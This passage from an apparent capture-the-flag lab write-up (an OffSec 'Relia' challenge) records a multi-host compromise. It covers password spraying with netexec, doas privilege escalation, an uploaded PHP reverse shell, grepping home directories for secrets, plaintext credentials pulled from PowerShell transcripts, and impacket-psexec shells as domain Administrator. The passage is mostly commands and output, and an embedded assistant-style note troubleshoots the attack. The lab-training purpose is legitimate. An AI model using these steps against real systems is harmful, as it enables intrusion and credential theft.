sshpass -p "Rb9kNokjDsjYyH" rsync andrew@172.16.10.20:/etc/ /opt/backup/etc/
```

| Hash                             | Type | Result   |
| -------------------------------- | ---- | -------- |
| 0814b6b7f0de51ecf54ca5b6e6e612bf | md5  | backups1 |
Crack amy hash on hashstation. 
`amy:backups1` 
`andrew:Rb9kNokjDsjYyH`

## .20

We spray andrew first. 
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ netexec ssh 172.16.243.0/24 -u andrew -p 'Rb9kNokjDsjYyH'         
SSH         172.16.243.19   22     172.16.243.19    [*] SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5
SSH         172.16.243.19   22     172.16.243.19    [-] andrew:Rb9kNokjDsjYyH
SSH         172.16.243.20   22     172.16.243.20    [*] SSH-2.0-OpenSSH_7.9 FreeBSD-20200214
SSH         172.16.243.20   22     172.16.243.20    [+] andrew:Rb9kNokjDsjYyH  Linux - Shell access!
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

We ssh .20 as andrew and ran linpeas.sh. ==🟢`20th flag:local.txt`==
```
══╣ Doas configuration rules (T1548.003)
Found: /usr/local/etc/doas.conf (-rw-r--r-- owner UID 0)                           
  /usr/local/etc/doas.conf:6 permit nopass :wheel
  /usr/local/etc/doas.conf:23 permit nopass andrew as root cmd service args apache24 onestart
POTENTIAL: a matching permit rule allows GTFOBins-capable command service as root without a password; a later rule may override it
Found: /usr/local/bin/../etc/doas.conf (-rw-r--r-- owner UID 0)
  /usr/local/bin/../etc/doas.conf:6 permit nopass :wheel
  /usr/local/bin/../etc/doas.conf:23 permit nopass andrew as root cmd service args apache24 onestart
POTENTIAL: a matching permit rule allows GTFOBins-capable command service as root without a password; a later rule may override it

$ id
uid=1001(andrew) gid=1001(andrew) groups=1001(andrew)
```

From linpeas.sh, we need to find someone in the wheel group to run doas as andrew is not in group wheel. We can however run `apache24 onestart` as andrew. 
```
doas service apache24 onestart
```

We can see there is website now at 172.16.243.20. Go to `/usr/local/www/apache24/phpMyAdmin`.
We notice we can write to the tmp folder. Upload pentestmonkey reverse php shell there.
```
$ ls -lah
total 724
drwxr-xr-x  13 root  wheel   1.0K Oct 31  2022 .
drwxr-xr-x   3 root  wheel   512B Oct 31  2022 ..
-rw-r--r--   1 root  wheel    20B May 11  2022 .rtlcssrc.json
-rw-r--r--   1 root  wheel    69B May 11  2022 babel.config.json
-rw-r--r--   1 root  wheel    63K May 11  2022 ChangeLog
-rw-r--r--   1 root  wheel   4.6K May 11  2022 composer.json
-rw-r--r--   1 root  wheel   256K May 11  2022 composer.lock
-rw-r--r--   1 root  wheel   4.7K Oct 31  2022 config.inc.php
-rw-r--r--   1 root  wheel   4.7K May 11  2022 config.sample.inc.php
-rw-r--r--   1 root  wheel   2.5K May 11  2022 CONTRIBUTING.md
drwxr-xr-x   3 root  wheel   512B May 11  2022 doc
drwxr-xr-x   2 root  wheel   512B Oct 31  2022 examples
-rw-r--r--   1 root  wheel    22K May 11  2022 favicon.ico
-rw-r--r--   1 root  wheel   1.0K May 11  2022 index.php
drwxr-xr-x   6 root  wheel   512B Oct 31  2022 js
drwxr-xr-x   4 root  wheel   512B Oct 31  2022 libraries
-rw-r--r--   1 root  wheel    18K May 11  2022 LICENSE
drwxr-xr-x  44 root  wheel   1.0K May 11  2022 locale
-rw-r--r--   1 root  wheel   2.7K May 11  2022 package.json
-rw-r--r--   1 root  wheel   1.5K May 11  2022 README
-rw-r--r--   1 root  wheel    29B May 11  2022 RELEASE-DATE-5.2.0
-rw-r--r--   1 root  wheel    26B May 11  2022 robots.txt
drwxr-xr-x   5 root  wheel   512B Oct 31  2022 setup
-rw-r--r--   1 root  wheel   1.1K May 11  2022 show_config_errors.php
drwxr-xr-x   2 root  wheel   512B Oct 31  2022 sql
drwxr-xr-x  26 root  wheel   1.5K Oct 31  2022 templates
drwxr-xr-x   6 root  wheel   512B Oct 31  2022 themes
drwxrwxrwx   3 root  wheel   512B Nov  1  2022 tmp
-rw-r--r--   1 root  wheel   965B May 11  2022 url.php
drwxr-xr-x  20 root  wheel   512B Oct 31  2022 vendor
-rw-r--r--   1 root  wheel   243K May 11  2022 yarn.lock
```

Browse to `http://172.16.243.20/phpMyAdmin/tmp/php-reverse-shell.php` and catch the shell and penelope port 5555. Execute below command to get root. ==🟢`21st flag:proof.txt`==
```
/usr/local/bin/doas sh
```

Left .6, .21, .30, .189

```
grep -rnIiE "password|passwd|pwd|pass|secret|token|api_key" /home          
/home/mountuser/.history:18:sshpass -p "DRtajyCwcbWvH/9" ssh mountuser@172.16.10.21
```

## .21

OMG WE CAN READ THE SHARES
```
(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ netexec smb 172.16.243.21 -u mountuser -p 'DRtajyCwcbWvH/9' 
SMB         172.16.243.21   445    FILES            [*] Windows Server 2022 Build 20348 x64 (name:FILES) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.21   445    FILES            [+] relia.com\mountuser:DRtajyCwcbWvH/9 

┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ netexec smb 172.16.243.21 -u mountuser -p 'DRtajyCwcbWvH/9' --shares
SMB         172.16.243.21   445    FILES            [*] Windows Server 2022 Build 20348 x64 (name:FILES) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.21   445    FILES            [+] relia.com\mountuser:DRtajyCwcbWvH/9 
SMB         172.16.243.21   445    FILES            [*] Enumerated shares
SMB         172.16.243.21   445    FILES            Share           Permissions     Remark
SMB         172.16.243.21   445    FILES            -----           -----------     ------
SMB         172.16.243.21   445    FILES            ADMIN$                          Remote Admin
SMB         172.16.243.21   445    FILES            apps            READ            
SMB         172.16.243.21   445    FILES            C$                              Default share
SMB         172.16.243.21   445    FILES            IPC$            READ            Remote IPC
SMB         172.16.243.21   445    FILES            monitoring      READ            
SMB         172.16.243.21   445    FILES            scripts         READ           
```

```
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ impacket-smbclient relia.com/mountuser:"DRtajyCwcbWvH/9"@172.16.243.21
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# ls
[-] No share selected
# use monitoring
# ls
drw-rw-rw-          0  Fri Oct 28 03:50:30 2022 .
drw-rw-rw-          0  Sat Nov 28 07:00:51 2026 ..
-rw-rw-rw-       3160  Thu Oct 20 10:47:38 2022 PowerShell_transcript.FILES.35fvmr5q.20221019013308.txt
-rw-rw-rw-       8860  Fri Oct 28 03:51:09 2022 PowerShell_transcript.FILES.9_DjDa0f.20221019132304.txt
-rw-rw-rw-      17267  Thu Oct 20 10:47:44 2022 PowerShell_transcript.FILES.aH73VcF9.20221019134841.txt
-rw-rw-rw-      31255  Thu Oct 20 10:47:47 2022 PowerShell_transcript.FILES.EAy4aUdb.20221019132030.txt
-rw-rw-rw-      40070  Thu Oct 20 10:47:50 2022 PowerShell_transcript.FILES.KaQUnRKP.20221019133200.txt
# mget *
[*] Downloading PowerShell_transcript.FILES.35fvmr5q.20221019013308.txt
[*] Downloading PowerShell_transcript.FILES.9_DjDa0f.20221019132304.txt
[*] Downloading PowerShell_transcript.FILES.aH73VcF9.20221019134841.txt
[*] Downloading PowerShell_transcript.FILES.EAy4aUdb.20221019132030.txt
[*] Downloading PowerShell_transcript.FILES.KaQUnRKP.20221019133200.txt
# 
```

Found `Administrator:vau!XCKjNQBv2$` credentials . In `PowerShell_transcript.FILES.9_DjDa0f.20221019132304.txt`
```
Transcript started, output file is C:\Users\Administrator\Documents\PowerShell_transcript.FILES.9_DjDa0f.20221019132304.txt
PS C:\Users\Administrator> $spass = ConvertTo-SecureString "vau!XCKjNQBv2$" -AsPlaintext -Force
PS C:\Users\Administrator> $cred = New-Object System.Management.Automation.PSCredential("RELIA\Administrator", $spass)
PS C:\Users\Administrator> Enter-PSSession -ComputerName INTRANET -Credential $cred
```

==🟢`22nd flag:proof.txt`==
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]  
└─$ impacket-psexec Administrator:'vau!XCKjNQBv2$'@172.16.243.21  
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[-] SMB SessionError: code: 0xc000006d - STATUS_LOGON_FAILURE - The attempted logon is invalid. This is either due to a bad username or authentication information.

┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ impacket-psexec relia.com/Administrator:'vau!XCKjNQBv2$'@172.16.243.21
```

### Notes:
Now the psexec failure — it's the **local-vs-domain** thing one more time (the theme of your whole run). Look at the difference:

- **netexec** showed `relia.com\Administrator` — it used **domain** auth (nxc defaults to the target's domain).
- **impacket-psexec** with just `Administrator:pass@host` and **no domain** defaults to authenticating as the **local** `FILES\Administrator` — a _different_ account whose password isn't this one. Hence `STATUS_LOGON_FAILURE`.

Add the domain prefix so psexec authenticates as the domain Administrator:

```
impacket-psexec relia.com/Administrator:'vau!XCKjNQBv2$'@172.16.243.21
```

The `relia.com/` is the whole fix — now it matches what netexec did. (Your single-quoting of the password is fine, since the exact same quoting worked for netexec.)

That'll drop you a SYSTEM shell on FILES. And since this is DA, point it straight at the DC for the domain proof:
## .6
==🟢`23rd flag:proof.txt`==
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ impacket-psexec relia.com/Administrator:'vau!XCKjNQBv2$'@172.16.243.6 
```

## .30

Somehow netexec scan missed out .30. We spray against it again. ==🟢`24th flag:proof.txt`==
```
┌──(kali㉿kali)-[~/Documents/ReverseShell]
└─$ netexec smb 172.16.243.30 -u Administrator -p 'vau!XCKjNQBv2$'  
SMB         172.16.243.30   445    WEBBY            [*] Windows Server 2022 Build 20348 x64 (name:WEBBY) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.30   445    WEBBY            [+] relia.com\Administrator:vau!XCKjNQBv2$ (Pwn3d!)
```


## .189
Final spray. ==🟢`25th flag:proof.txt`==
```
┌──(kali㉿kali)-[~/Documents/ReverseShell]
└─$ netexec smb 192.168.243.189 -u Administrator -p 'vau!XCKjNQBv2$'    
SMB         192.168.243.189 445    MAIL             [*] Windows Server 2022 Build 20348 x64 (name:MAIL) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         192.168.243.189 445    MAIL             [+] relia.com\Administrator:vau!XCKjNQBv2$ (Pwn3d!)

┌──(kali㉿kali)-[~/Documents/ReverseShell]
└─$ impacket-psexec relia.com/Administrator:'vau!XCKjNQBv2$'@192.168.243.189
```


